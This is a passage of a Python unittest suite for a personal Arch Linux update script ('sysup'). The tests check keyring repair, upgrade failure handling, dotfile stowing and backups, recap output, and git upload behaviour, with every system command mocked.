"""Isolated regressions. SYSUP_SCRIPT can point at a pre-fix snapshot."""
import re
import os
import fcntl
import threading
from pathlib import Path
import json
import shlex
import shutil
import subprocess
import tempfile
import time
import unittest


SCRIPT = Path(os.environ.get("SYSUP_SCRIPT", Path(__file__).resolve().parents[1]
                             / "scripts/.local/bin/sysup")).resolve()


class FixtureCase(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(prefix="sysup-test-")
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        self.home = self.root / "home"
        self.home.mkdir()
        self.bin = self.root / "bin"
        self.bin.mkdir()
        # Restricted PATH: system/package commands cannot accidentally run.
        for name in ("bash", "cat", "grep", "sed", "awk", "cut", "tail", "head",
                     "tr", "sort", "tee", "date", "mkdir", "cp", "rm", "dirname",
                     "basename", "mktemp", "python3", "readlink", "jq", "flock", "mv", "ln", "du", "xargs", "echo",
                     "nice", "ionice", "timeout", "install", "stat", "id", "sh", "uniq"):
            (self.bin / name).symlink_to(Path("/usr/bin") / name)
        for name in ("pacman", "paru", "sudo", "systemctl", "stow", "git",
                     "flatpak", "paccache", "curl", "pacman-key", "makepkg"):
            self.mock(name, 'printf "%s\\n" "$0 $*" >> "$CALLS"; exit 97')
        self.mock("codex", "exit 0")
        self.mock("getent", "exit 0")  # DNS up unless a test says otherwise
        self.env = {**os.environ, "HOME": str(self.home), "PATH": str(self.bin), "NO_COLOR": "1",
                    "SYSUP_DOTS": str(self.home / "Projects/dots"),
                    "HOSTNAME": "desktop", "XDG_STATE_HOME": str(self.home / ".state"),
                    "CALLS": str(self.root / "calls"), "SCRIPT": str(SCRIPT)}
        self.env.pop("BASH_ENV", None)
        self.env["SYSUP_NEWS_URL"] = ""                          # no Arch news download
        (self.root / "proc").mkdir()
        self.env["SYSUP_PROC"] = str(self.root / "proc")         # not this PC's processes
        self.env.pop("SKIP_PHASES", None)
        # Run plan written by `vj plan`; tests write the list files directly.
        self.plan_dir = self.root / "plan"
        self.plan_dir.mkdir()
        self.env["SYSUP_PLAN_DIR"] = str(self.plan_dir)
        # Existing tests treat the repo root as the dotfile set (the pre-dotsets layout).
        self.env["SYSUP_DOTSET_DIR"] = str(self.home / "Projects/dots")
        for n in ("etc.list", "systemd-mask.list", "systemd-disable.list", "audit-ignore-units.list",
                  "flatpak-override.list", "groups.list", "pacnew.list"):
            (self.plan_dir / n).write_text("")
        (self.plan_dir / "env").write_text(f"SYSUP_PROFILE=desktop\nSYSUP_DOTSET_DIR={self.env['SYSUP_DOTSET_DIR']}\n")

    def plan(self, name, content):
        path = self.plan_dir / name
        path.write_text(content)
        return path

    def mock(self, name, body):
        f = self.bin / name
        if f.is_symlink():
            f.unlink()
        # paru -Si (conflict lookup) answers nothing; a body starting "#si" handles it itself.
        if name == "paru" and not body.startswith("#si"):
            body = '[ "$1" = -Si ] && exit 0\n' + body
        f.write_text("#!/bin/bash\n" + body + "\n")
        f.chmod(0o755)

    def shell(self, body):
        return subprocess.run(["/usr/bin/bash", "-c", 'source "$SCRIPT"\n' + body],
                              env=self.env, text=True, capture_output=True, timeout=10,
                              stdin=subprocess.DEVNULL)

    def cli(self, *args):
        return subprocess.run(["/usr/bin/bash", str(SCRIPT), *args], env=self.env,
                              text=True, capture_output=True, timeout=10,
                              stdin=subprocess.DEVNULL)

    def fixture_repo(self):
        repo = self.home / "Projects/dots"
        (repo / "sample").mkdir(parents=True)
        (repo / "sample/config file").write_text("repo original")
        (self.home / "config file").write_text("live original")
        return repo

    def conflict_mock(self):
        self.mock("stow", '''
case " $* " in
  *" -n "*) echo '  * cannot stow sample/config file over existing target config file since neither a link nor a directory and --adopt not specified' >&2; exit 1 ;;
  *" --adopt "*) echo adopted >> "$CALLS" ;;
esac
''')


class ReviewTests(FixtureCase):
    def test_phase_stops_after_keyring_failure(self):
        r = self.shell('''
_needs_run() { return 0; }
sudo() { echo "sudo $*"; [[ "$*" != "pacman-key --init" ]]; }
_mark_done() { echo BAD_STAMP; }
_run_phase sources reset_keyrings
echo BAD_CONTINUED
''')
        self.assertNotEqual(r.returncode, 0, r.stdout)
        self.assertNotIn("BAD_STAMP", r.stdout)
        self.assertNotIn("BAD_CONTINUED", r.stdout)

    def test_keyserver_outage_does_not_abort_sources(self):
        r = self.shell('''
_needs_run() { return 0; }
sudo() { echo "sudo $*"; case "$*" in *--recv-keys*|*--list-keys*) return 2 ;; esac; }
_mark_done() { echo BAD_STAMP; }
_run_phase sources reset_keyrings
echo CONTINUED
print_recap
''')
        self.assertIn("CONTINUED", r.stdout)
        self.assertNotIn("BAD_STAMP", r.stdout)
        self.assertIn("keys.openpgp.org", r.stdout)
        self.assertIn("could not trust repo key F3B607488DB35A47", r.stdout)
        self.assertNotEqual(r.returncode, 0)

    def test_populated_key_is_signed_without_keyserver(self):
        r = self.shell('''
_needs_run() { return 0; }
sudo() { echo "sudo $*"; }
_mark_done() { echo STAMPED; }
reset_keyrings
''')
        self.assertNotIn("--recv-keys", r.stdout)
        self.assertIn("sudo pacman-key --lsign-key F3B607488DB35A47", r.stdout)
        self.assertIn("STAMPED", r.stdout)

    def test_failed_upgrade_skips_dependent_packages_and_keeps_cleanup(self):
        r = self.shell("""
for helper in _pacman_verbose_lists _pacman_download_timeout _ensure_locales \
    _etc_files _fake_joysticks_off _remove_orphans _remove_conflicts _demote_packages \
    _check_disk_space _review_aur_updates _estimate_aur_builds _unit_versions \
    _restart_changed_units; do
    eval "$helper() { :; }"
done
_syuu() { return 1; }
_sync_pinned() { echo PIN_INSTALL; }
_install_list() { echo PACKAGE_INSTALL; }
clean_caches() { echo CLEANUP; }
CLEAN=true
install_all
print_recap
""")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("CLEANUP", r.stdout)
        self.assertNotIn("PACKAGE_INSTALL", r.stdout)
        self.assertNotIn("PIN_INSTALL", r.stdout)

    def test_aur_build_failure_still_installs_new_packages(self):
        # The repo upgrade finished; only an AUR package failed to build.
        r = self.shell("""
for helper in _pacman_verbose_lists _pacman_download_timeout _ensure_locales \
    _etc_files _fake_joysticks_off _remove_orphans _remove_conflicts _demote_packages \
    _check_disk_space _review_aur_updates _estimate_aur_builds _unit_versions \
    _restart_changed_units; do
    eval "$helper() { :; }"
done
_syuu() { SYUU_FAIL_DETAIL="AUR build failed: foo-git"; return 1; }
_install_list() { echo PACKAGE_INSTALL; }
clean_caches() { :; }
install_all
""")
        self.assertIn("PACKAGE_INSTALL", r.stdout, r.stdout + r.stderr)

    def test_missing_aur_dependency_names_it_and_still_installs(self):
        # 2026-12-17: dux-calendar-bin 2.2 wanted libdux-qt-runtime.so after the repo upgrade had finished.
        log = self.root / "paru.log"
        log.write_text(":: Starting full system upgrade...\n there is nothing to do\n"
                       ":: Looking for AUR upgrades...\n:: Resolving dependencies...\n"
                       "error: could not find all required packages:\n"
                       "    libdux-qt-runtime.so (wanted by: dux-calendar-bin)\n")
        r = self.shell(f'_syuu_fail_detail "{log}"')
        self.assertEqual(r.stdout.strip(),
                         "AUR dependency missing: libdux-qt-runtime.so (wanted by: dux-calendar-bin)")
        r = self.shell("""
for helper in _pacman_verbose_lists _pacman_download_timeout _ensure_locales \
    _etc_files _fake_joysticks_off _remove_orphans _remove_conflicts _demote_packages \
    _check_disk_space _review_aur_updates _estimate_aur_builds _unit_versions \
    _restart_changed_units; do
    eval "$helper() { :; }"
done
_syuu() { SYUU_FAIL_DETAIL=$(_syuu_fail_detail "%s"); return 1; }
_install_list() { echo PACKAGE_INSTALL; }
clean_caches() { :; }
install_all
""" % log)
        self.assertIn("PACKAGE_INSTALL", r.stdout, r.stdout + r.stderr)

    def test_missing_repo_package_still_blocks_installs(self):
        log = self.root / "pacman.log"
        log.write_text("error: could not find all required packages:\n    foo (wanted by: bar)\n")
        r = self.shell(f'_syuu_fail_detail "{log}"')
        self.assertEqual(r.stdout.strip(), "could not find all required packages: foo (wanted by: bar)")

    def test_unknown_trust_without_mapped_key_refreshes_keyrings(self):
        r = self.shell("""
sudo() { echo "SUDO $*" >> "$CALLS"; }
_trust_key() { echo "TRUST $1" >> "$CALLS"; }
_fix_untrusted_keys 'error: somepkg: signature from "X <x@y>" is unknown trust' && echo FIXED
""")
        calls = (self.root / "calls").read_text()
        self.assertIn("SUDO pacman-key --populate", calls)
        self.assertIn("TRUST F3B607488DB35A47", calls)
        self.assertIn("FIXED", r.stdout)

    def test_update_failure_reaches_nonzero_recap(self):
        r = self.shell('''
_init_runtime
detect_machine() { :; }
_package_preflight() { :; }
refresh_mirrors() { :; }
_syuu() { return 42; }
flatpak_update() { :; }
check_flatpak_orphans() { :; }
clean_caches() { echo CLEANUP_REACHED; }; CLEAN=true
deploy_dotfiles() { :; }; dms_import() { :; }
update
''')
        self.assertIn("CLEANUP_REACHED", r.stdout)
        self.assertNotEqual(r.returncode, 0, r.stdout)
        self.assertEqual(r.stdout.count("▶ Report"), 1, r.stdout)

    def test_menu_runs_end_with_one_recap(self):
        # 2026-12-18, user: a check and an update from the menu printed a recap each.
        f = self.root / "recap"
        child = ('SYSUP_RECAP_FILE=%s; _record %s ok; warn "%s"; warn "reboot needed"; print_recap; echo "RC=$?"')
        a = self.shell(child % (f, "firmware", "pam changed"))
        b = self.shell(child % (f, "full-upgrade", "kept pcre2"))
        for r in (a, b):
            self.assertNotIn("▶ Report", r.stdout)
            self.assertIn("RC=0", r.stdout)
        r = self.shell(f'_menu_recap {f}')
        self.assertEqual(r.stdout.count("▶ Report"), 1, r.stdout)
        self.assertEqual(r.stdout.count("reboot needed"), 1)
        for want in (r"  firmware +done ", r"  full-upgrade +done ", "pam changed", "kept pcre2"):
            self.assertRegex(r.stdout, want)
        self.assertFalse(f.exists())

    def test_a_failure_is_red_and_shown_once(self):
        # 2026-12-18, user: colours. A failure was a yellow warning too, so the recap listed it twice.
        self.env.pop("NO_COLOR")
        r = self.shell('_failw npm "failed to install: x"; note "a note"; print_recap')
        self.assertIn("\033[1;31m==> ERROR:\033[0m failed to install: x", r.stdout)   # plain text after the prefix (2026-12-23, user)
        self.assertEqual(r.stdout.count("failed to install: x"), 2, r.stdout)   # live + recap row
        self.assertNotIn("failed (✗ above)", r.stdout)                           # no totals line (2026-12-22)
        self.assertIn("\033[1;34m  ->\033[0m a note", r.stdout)
        r = self.shell('_can_ask() { return 1; }; warn "w one"; _recap_table')
        self.assertIn("\033[1;33m==> WARNING:\033[0m w one", r.stdout)
        self.assertNotIn("\033[1m", r.stdout.replace("\033[1m▶", ""))   # bold: only the banner

    def test_long_lists_become_columns(self):
        # 2026-12-24, user: more than one item is always a table (one line when it fit before).
        self.env.pop("NO_COLOR")
        r = self.shell('_ok_list "already installed" a; _ok_list "already installed" b; _ok_flush; ok "x: y"')
        self.assertEqual(r.stdout, "        already installed (2):\033[0m\n            a  b\n\033[0;32m    x:\033[0m y\n")   # white, not green
        r = self.shell('_FOLD=true; _ok_list "tweaks already set" a; _ok_list "tweaks already set" b; _ok_flush')
        # The items too, on the screen as well (2026-12-29, user: a number alone doesn't say which)
        self.assertEqual(r.stdout, "    system tweaks already set (2):\033[0m\n        a  b\n")
        r = self.shell('COLUMNS=40; _ok_items stowed a b; _ok_items stowed alpha beta gamma delta epsilon zeta')
        # By length and downwards: a column holds names of about one width (2026-12-29, user).
        # 2026-12-18, user: the task green, the items in the normal colour
        self.assertIn("\033[0;32m    stowed (2):\033[0m\n        a  b\n", r.stdout)
        out = r.stdout.replace("\033[0;32m", "").replace("\033[0m", "")
        self.assertIn("    stowed (6):\n        beta  alpha  delta\n        zeta  gamma  epsilon\n", out)

    def test_question_times_out_and_skips_the_rest(self):
        # 2026-12-18, user: end-of-run questions get a countdown; silence = skip.
        r = self.shell('_ask "Q? [y/N]" <<< "Yes"; echo "A=[$FIX_REPLY]"; _ASK_SECS=1; /usr/bin/sleep 3 | { _ask "Q?"; echo "B=[$FIX_REPLY]"; _ask "Q2?" <<< y; echo "C=[$FIX_REPLY]"; }')
        self.assertIn("A=[yes]", r.stdout)
        self.assertIn("B=[]", r.stdout)
        self.assertIn("C=[]", r.stdout)
        self.assertIn("(1s) \0338\033[Kno answer in 1 s", r.stdout)   # on the question's row (2026-12-28, user)
        self.assertIn("(1s)", r.stdout)
        # Enter shows the default it stands for (2026-12-29, user: an empty row looked like nothing happened)
        for q, want in (("[y/N]", "n"), ("[Y/n]", "y"), ("[l]og / [s]kip", "")):
            r = self.shell(f'_ask "Q? {q}" <<< ""; echo "A=[$FIX_REPLY]"')
            self.assertTrue(r.stdout.endswith(f"\033[K{want}\nA=[]\n"), r.stdout)
        # A refused fix says what happens to it on the same row (2026-12-29, user: a row of its own)
        for key in ("", "n"):
            r = self.shell("_can_ask() { return 0; }; _FIXES=($'demo\\tx'); _fix_demo() { _ask 'Q? [y/N]'; [[ $FIX_REPLY == y ]]; }; "
                           f'_offer_fixes <<< "{key}"; echo "|end"')
            self.assertIn("\033[Kn: skipped", r.stdout, r.stderr)
            self.assertNotIn("->", r.stdout)

    def test_countdown_never_wraps(self):
        # 2026-12-23, user: a countdown that wrapped on the bottom row scrolled, a new row every second.
        for n, own_row in ((10, False), (29, False), (30, True), (34, True), (36, True), (37, False), (70, True)):
            r = self.shell(f'COLUMNS=40; _ask "{"q" * n}" <<< y; echo "A=[$FIX_REPLY]"')
            self.assertIn("A=[y]", r.stdout, r.stdout + r.stderr)
            self.assertEqual("q \n   \x1b7" in r.stdout, own_row, (n, r.stdout))

    def test_restart_fix_shows_a_table_then_only_failures(self):
        # 2026-12-24, user: the reason in the table that asks; after it only failures, which stay in the Report.
        body = r'''_sc() { echo "R $*" >> "$CALLS.sc"; [[ $3 != bad.service ]]; }
for u in cups foo bad; do _STALE+=("$u.service"$'\t'system$'\t'"restart the service"); done
_fix_restart "system:cups.service user:foo.service system:bad.service"'''
        r = self.shell("set +e; " + body + " <<< y; _stale_table")
        self.assertRegex(r.stdout, r"Restart these services now:\n    SERVICE +KIND +REASON\n    cups\.service +system +replaced libraries\n"
                                   r"    foo\.service +user +replaced libraries\n    bad\.service +system +replaced libraries\n.*Restart them\? \[y/N\]")
        self.assertIn("(15s)", r.stdout)
        self.assertNotRegex(r.stdout.split("Restart them?")[1], r"SERVICE|cups|foo")   # only failures after it
        self.assertIn("bad.service restart failed", r.stdout)
        self.assertIn("(1), to fix all of them: restart the service\n        bad\n", r.stdout)
        sc = Path(self.env["CALLS"] + ".sc")
        self.assertEqual(len(sc.read_text().splitlines()), 3)
        sc.unlink()
        self.shell("set +e; " + body + " <<< n")
        self.assertNotIn("SERVICE", self.shell("set +e; _ASK_GONE=true; " + body).stdout)   # nobody there: no table either
        self.assertFalse(sc.exists())

    def test_services_in_use_are_never_offered_a_restart(self):
        for unit, kind, offered in (("docker", "system", False), ("NetworkManager", "system", False), ("proton.VPN", "system", False),
                                    ("wpa_supplicant", "system", False), ("cups", "system", True), ("ollama", "system", True),
                                    ("pipewire-pulse", "user", False), ("gnome-keyring-daemon", "user", False),
                                    ("app-x@autostart", "user", False), ("dbus-:1.2-org.x", "user", False), ("dcal", "user", True)):
            r = self.shell(f"python3() {{ printf '{kind}\\t{unit}.service\\t\\n'; }}; check_stale_libs; echo \"FIX=${{_FIXES[*]}}\"")
            self.assertEqual(f"FIX=restart\t{kind}:{unit}.service\n" in r.stdout, offered, (unit, r.stdout, r.stderr))

    def test_missing_repo_or_plain_folder_is_a_warning(self):
        # llm-wiki (2026-12-24) is listed before it exists on GitHub.
        plan = self.root / "plan"
        plan.mkdir(exist_ok=True)
        (plan / "projects.list").write_text("full\tu1\ngone\tu2\nbroken\tu3\n")
        (self.home / "Projects/full").mkdir(parents=True)
        (self.home / "Projects/full/note.md").write_text("mine")
        self.mock("git", 'case "$*" in *u2*) echo "ERROR: Repository not found." >&2;; *) echo "fatal: no route" >&2;; esac; exit 128')
        r = self.shell(f'SYSUP_PLAN_DIR="{plan}"; clone_projects missing; echo "FAILED=${{_RESULT_NAMES[*]}}"')
        self.assertIn("full: ~/Projects/full is a plain folder", r.stdout, r.stderr)
        self.assertIn("gone: not on GitHub yet", r.stdout)
        self.assertIn("FAILED=repo:broken\n", r.stdout)
        self.assertEqual((self.home / "Projects/full/note.md").read_text(), "mine")

    def test_recap_layout_is_the_same_for_every_command(self):
        # Unselected phases and the phase:/action: prefixes never show; every
        # command ends with the same totals line, even with nothing recorded.
        r = self.shell('''
_init_runtime
SKIP_PHASES="sources install dotfiles audit"
phase_configure() { _act optimize true; }
_run_phase sources false
_run_phase configure phase_configure
_run_phase audit false
warn "one warning"
print_recap
_RESULT_NAMES=(); _RESULT_STATES=(); _RESULT_NOTES=(); WARNINGS=()
print_recap
''')
        self.assertEqual(r.returncode, 0, r.stdout)
        self.assertNotIn("not selected", r.stdout)
        self.assertNotIn("phase:", r.stdout)
        self.assertNotIn("action:", r.stdout)
        self.assertRegex(r.stdout, r"  optimize +done \d{4}-")
        self.assertIn("one warning", r.stdout)
        self.assertIn("(nothing to do)", r.stdout)
        self.assertEqual(r.stdout.count("▶ Report"), 2)
        self.assertNotIn("everything worked", r.stdout)                         # no totals line (2026-12-22, user)

    def test_backup_failure_prevents_adoption(self):
        self.fixture_repo()
        self.conflict_mock()
        r = self.shell('''
echo sample > "$SYSUP_PLAN_DIR/stow.list"
STOW_ADOPT=true
git() { :; }
_stow_niri_cfg() { :; }
cp() { return 42; }
deploy_dotfiles
print_recap
''')
        calls = Path(self.env["CALLS"])
        self.assertFalse(calls.exists() and "adopted" in calls.read_text(), r.stdout)
        self.assertNotEqual(r.returncode, 0)

    def test_only_scripts_is_stowed_unfolded(self):
        # A folded ~/.local/bin made every installer write into the repo.
        repo = self.fixture_repo()
        (repo / "scripts").mkdir()
        self.mock("stow", 'printf "%s\\n" "$*" >> "$CALLS"')
        r = self.shell('''
echo sample > "$SYSUP_PLAN_DIR/stow.list"
git() { :; }
_stow_niri_cfg() { :; }
deploy_dotfiles
''')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env["CALLS"]).read_text().splitlines()
        self.assertIn("--restow --no-folding -t %s scripts" % self.home, calls)
        self.assertIn("--restow -t %s sample" % self.home, calls)
        self.assertEqual(sum("--no-folding" in c for c in calls), 1, calls)

    def test_any_package_with_etc_goes_to_root(self):
        # Was a hardcoded ollama|brave case (2026-12-15): a new /etc package needed code.
        repo = self.fixture_repo()
        (repo / "policy/etc/app").mkdir(parents=True)
        self.mock("stow", 'printf "%s\\n" "stow $*" >> "$CALLS"')
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; [ "$1" = stow ] && shift && stow "$@"; exit 0')
        r = self.shell('''
printf 'sample\npolicy\n' > "$SYSUP_PLAN_DIR/stow.list"
git() { :; }
_stow_niri_cfg() { :; }
deploy_dotfiles
''')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env["CALLS"]).read_text()
        self.assertIn("sudo stow --restow -t / policy", calls)
        self.assertIn("--restow -t %s sample" % self.home, calls)

    def test_unrecognised_conflict_aborts_backup(self):
        self.fixture_repo()
        self.mock("stow", "echo 'new unrecognised conflict format' >&2; exit 1")
        r = self.shell('_adopt_backup -t "$HOME" sample')
        self.assertNotEqual(r.returncode, 0, r.stdout)

    def test_backup_uses_target_and_preserves_both_versions(self):
        repo = self.fixture_repo()
        target = self.root / "other-target"
        target.mkdir()
        (target / "config file").write_text("other live")
        self.conflict_mock()
        self.env["TARGET"] = str(target)
        r = self.shell('cd "$DOTS_DIR"\n_adopt_backup -t "$TARGET" sample')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        contents = [p.read_text() for p in (self.home / ".state").rglob("*") if p.is_file()]
        self.assertIn("other live", contents)
        self.assertIn("repo original", contents)
        self.assertEqual((repo / "sample/config file").read_text(), "repo original")

    def test_missing_backup_source_aborts(self):
        self.fixture_repo()
        (self.home / "config file").unlink()
        self.conflict_mock()
        r = self.shell('cd "$DOTS_DIR"\n_adopt_backup -t "$HOME" sample')
        self.assertNotEqual(r.returncode, 0, r.stdout)

    def test_malformed_scanner_cannot_print_partial_clean_verdict(self):
        (self.home / ".local/share/aur-malware-check").mkdir(parents=True)
        r = self.shell('''
_update_malware_defs() { :; }
python() { echo '{"exit_code":0,"warnings":["bad schema"]}'; }
check_aur_malware
''')
        self.assertNotEqual(r.returncode, 0, r.stdout)
        self.assertNotIn("attack scan): clean", r.stdout)

    def test_unselected_pacnew_is_successful_skip(self):
        self.mock("pacdiff", "exit 0")
        r = self.shell('check_pacnew\necho SKIPPED_OK')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("SKIPPED_OK", r.stdout)

    def test_runtime_failure_reports_before_exit(self):
        r = self.shell('''
_init_runtime
broken_step() { false; echo BAD_CONTINUED; }
_run_phase fixture broken_step
''')
        self.assertNotEqual(r.returncode, 0, r.stdout)
        self.assertNotIn("BAD_CONTINUED", r.stdout)
        self.assertIn("remaining work aborted", r.stdout)

    def test_rebuild_scans_before_mutation(self):
        self.mock("checkrebuild", "printf 'foreign\\texample\\n'")
        self.mock("paru", 'echo BAD_REBUILD >> "$CALLS"')
        # No definitions can be refreshed: git is the default failing mock.
        r = self.cli("--actions", "rebuild")
        self.assertNotEqual(r.returncode, 0, r.stdout)
        calls = Path(self.env["CALLS"])
        self.assertFalse(calls.exists() and "BAD_REBUILD" in calls.read_text())

    def test_rebuild_runs_alone_and_with_an_update(self):
        stubs = 'check_rebuilds() { echo "REBUILD $AUDIT_REBUILD"; }; check_python_rebuilds() { :; }; phase_audit() { echo AUDIT; }; _wait_online() { return 0; }\n'
        r = self.shell(stubs + 'detect_machine() { :; }; _ensure_dots_repo() { :; }; _package_preflight() { echo GATE; }\n'
                       'SYSUP_ACTIONS=rebuild; bootstrap')
        self.assertIn("GATE", r.stdout, r.stderr)
        self.assertIn("REBUILD true", r.stdout)
        self.assertNotIn("AUDIT", r.stdout)
        r = self.shell(self.UPDATE_ALL + stubs + "REBUILD=true LAUNCHERS=true; update")
        got = [l for l in r.stdout.splitlines() if l.split()[0:1] and l.split()[0] in ("INSTALL", "REBUILD", "LINK", "LAUNCH")]
        self.assertEqual(got, ["INSTALL", "REBUILD true", "LINK", "LAUNCH"], r.stderr)

    UPDATE_ALL = """
detect_machine() { :; }; refresh_mirrors() { :; }; _package_preflight() { :; }; install_all() { echo INSTALL; }
check_held_updates() { :; }; _refresh_update_count() { :; }; enable_services() { :; }; optimize_system() { :; }; _dms_niri_only() { :; }; _keyboard_layout() { :; }; _stale_app_locks() { :; }; _prune_before_update() { :; }
deploy_dotfiles() { echo LINK; }; maintain_launchers() { echo LAUNCH; }
"""

    def test_configure_rebuild_action_scans_first(self):
        r = self.shell('''
SYSUP_ACTIONS=rebuild
detect_machine() { MACHINE=desktop; }
_ensure_dots_repo() { :; }
_check_packages_against_malware() { :; }
check_aur_malware() { echo GATE; exit 7; }
rebuild_packages() { echo BAD_REBUILD; }
bootstrap
''')
        self.assertEqual(r.returncode, 7, r.stdout + r.stderr)
        self.assertNotIn("BAD_REBUILD", r.stdout)


class FollowupFixTests(FixtureCase):
    def test_conflict_preserves_working_symlink(self):
        repo = self.fixture_repo()
        (repo / 'sample/working').write_text('working config')
        link = self.home / 'working'
        link.symlink_to(repo / 'sample/working')
        self.mock('stow', '''
case " $* " in
  *" -D "*) rm -f "$HOME/working"; exit 0 ;;
  *) echo 'conflicting existing target config file' >&2; exit 1 ;;
esac
''')
        r = self.shell('''
echo sample > "$SYSUP_PLAN_DIR/stow.list"
git() { :; }
_stow_niri_cfg() { :; }
deploy_dotfiles
print_recap
''')
        self.assertNotEqual(r.returncode, 0, r.stdout)
        self.assertTrue(link.is_symlink(), r.stdout + r.stderr)
        self.assertEqual(link.read_text(), 'working config')

    def test_failed_installer_pipeline_is_not_success(self):
        repo = self.fixture_repo()
        (repo / '.install-scripts.list').write_text('false | true\n')
        r = self.shell('run_install_scripts\nprint_recap')
        self.assertNotEqual(r.returncode, 0, r.stdout)
        self.assertNotIn('done: false | true', r.stdout)

    def test_failed_cache_cleanup_is_not_success(self):
        r = self.shell('''
sudo() { echo "attempt $*"; return 42; }
clean_caches
echo CLEANUP_RETURNED
print_recap
''')
        self.assertNotEqual(r.returncode, 0, r.stdout)
        self.assertIn('attempt paccache -rk2', r.stdout)
        self.assertIn('attempt paccache -ruk0', r.stdout)
        self.assertIn('CLEANUP_RETURNED', r.stdout)
        self.assertNotIn('space cleaned up', r.stdout)


class UploadTests(FixtureCase):
    def setUp(self):
        super().setUp()
        self.mock('git', '''
printf '%s\\n' "$*" >> "$CALLS"
shift 2
case "$1" in
  symbolic-ref) echo main ;;
  config) case "$3" in *.remote) echo origin ;; *.merge) echo refs/heads/main ;; esac ;;
  status) printf '%s' "${UPLOAD_CHANGES-M config}" ;;
  commit) [[ "${UPLOAD_FAIL:-}" != commit ]] ;;
  push) [[ "${UPLOAD_FAIL:-}" != push ]] ;;
esac
''')

    def test_menu_uses_stable_ids_and_one_dms_import(self):
        r = self.shell('''
printf '%s\\n' "${MENU_ORDER[@]}"
''')
        self.assertEqual(r.returncode, 0, r.stderr)
        ids = r.stdout.splitlines()
        self.assertIn('stow-symlinks', ids)
        self.assertIn('export', ids)
        self.assertNotIn('dms-export', ids)
        self.assertIn('dotfiles-upload', ids)
        self.assertEqual(ids.count('dms-import'), 1)
        self.assertNotIn('dotfiles-import', ids)
        self.assertNotIn('dotfiles', ids)

    def test_old_ids_alias_merged_actions(self):
        r = self.shell('''
CONFIGURE_PROMPTED=true
CONFIGURE_ITEMS=$'export\\nlaunchers'
dms_export() { echo DMS; }
setup_steam_launchers() { echo STEAM; }
check_app_launchers() { echo APPS; }
phase_configure
for a in steam-launchers app-launchers python-rebuild dms-export stow-settings dotfiles-export dotfiles-pull; do echo "$a=${ACTION_ALIASES[$a]}"; done
''')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        for word in ("DMS", "STEAM", "APPS", "steam-launchers=launchers",
                     "python-rebuild=rebuild", "dms-export=export", "stow-settings=dotfiles-save",
                     "dotfiles-export=dotfiles-upload", "dotfiles-pull=dotfiles"):   # renamed 2026-12-15
            self.assertIn(word, r.stdout)

    def test_declined_staging_does_not_modify_or_push(self):
        r = self.shell('_confirm() { return 1; }\ndotfiles_upload\nprint_recap')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env['CALLS']).read_text()
        for action in (' add ', ' commit ', ' push '):
            self.assertNotIn(action, calls)

    def test_upload_commits_before_pushing_configured_branch(self):
        r = self.shell('_confirm() { return 0; }\ndotfiles_upload <<< "Sync dotfiles"\nprint_recap')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env['CALLS']).read_text()
        self.assertLess(calls.index(' add -A'), calls.index(' commit -m Sync dotfiles'))
        self.assertLess(calls.index(' commit -m Sync dotfiles'), calls.index(' push origin HEAD:refs/heads/main'))
        self.assertNotIn('--force', calls)

    def test_commit_failure_never_pushes(self):
        self.env['UPLOAD_FAIL'] = 'commit'
        r = self.shell('_confirm() { return 0; }\ndotfiles_upload <<< "Sync dotfiles"\nprint_recap')
        self.assertNotEqual(r.returncode, 0, r.stdout)
        self.assertNotIn(' push ', Path(self.env['CALLS']).read_text())

    def test_push_failure_is_reported(self):
        self.env['UPLOAD_FAIL'] = 'push'
        r = self.shell('_confirm() { return 0; }\ndotfiles_upload <<< "Sync dotfiles"\nprint_recap')
        self.assertNotEqual(r.returncode, 0, r.stdout)
        self.assertIn('local commits preserved', r.stdout)

    def test_push_failure_sends_changes_by_report(self):
        # 2026-12-18, user: a machine that can't push sends its changes with the online report.
        self.env['UPLOAD_FAIL'] = 'push'
        self.env['SYSUP_REPORT_URL'] = 'https://ntfy.invalid/t'
        r = self.shell('_confirm() { return 0; }\ncheck_local_changes() { _LOCAL_DIFF=$(mktemp); }\n'
                       'dotfiles_upload <<< "Sync dotfiles"\necho "STOW=$_REPORT_STOW"; print_recap')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn('STOW=true', r.stdout)
        self.assertIn('changes sent with the online report', r.stdout)

    def test_clean_tree_can_retry_push_without_commit(self):
        self.env['UPLOAD_CHANGES'] = ''
        r = self.shell('_confirm() { return 0; }\ndotfiles_upload\nprint_recap')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env['CALLS']).read_text()
        self.assertNotIn(' commit ', calls)
        self.assertIn(' push origin HEAD:refs/heads/main', calls)

    def test_upload_runs_after_export(self):
        r = self.shell('''
CONFIGURE_PROMPTED=true
CONFIGURE_ITEMS=$'export — export\\ndotfiles-upload — upload'
dms_export() { echo EXPORTED; }
dotfiles_upload() { echo UPLOADED; }
phase_configure
''')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertLess(r.stdout.index('EXPORTED'), r.stdout.index('UPLOADED'))

    def test_services_run_after_stow(self):
        # user units (sysup-check.timer) are stow links: enabling before stow fails
        r = self.shell('''
CONFIGURE_PROMPTED=true
CONFIGURE_ITEMS=$'services — svc\\nstow-symlinks — stow'
enable_services() { echo SERVICES; }
deploy_dotfiles() { echo STOWED; }
phase_configure
''')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertLess(r.stdout.index('STOWED'), r.stdout.index('SERVICES'))

    def test_noninteractive_upload_is_skipped(self):
        r = self.shell('INTERACTIVE=false\ndotfiles_upload\nprint_recap')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertFalse(Path(self.env['CALLS']).exists())

    def test_dotfiles_import_copies_overrides_without_git_or_stow(self):
        repo = self.fixture_repo()
        source = repo / 'niri/.config/niri/dms'
        source.mkdir(parents=True)
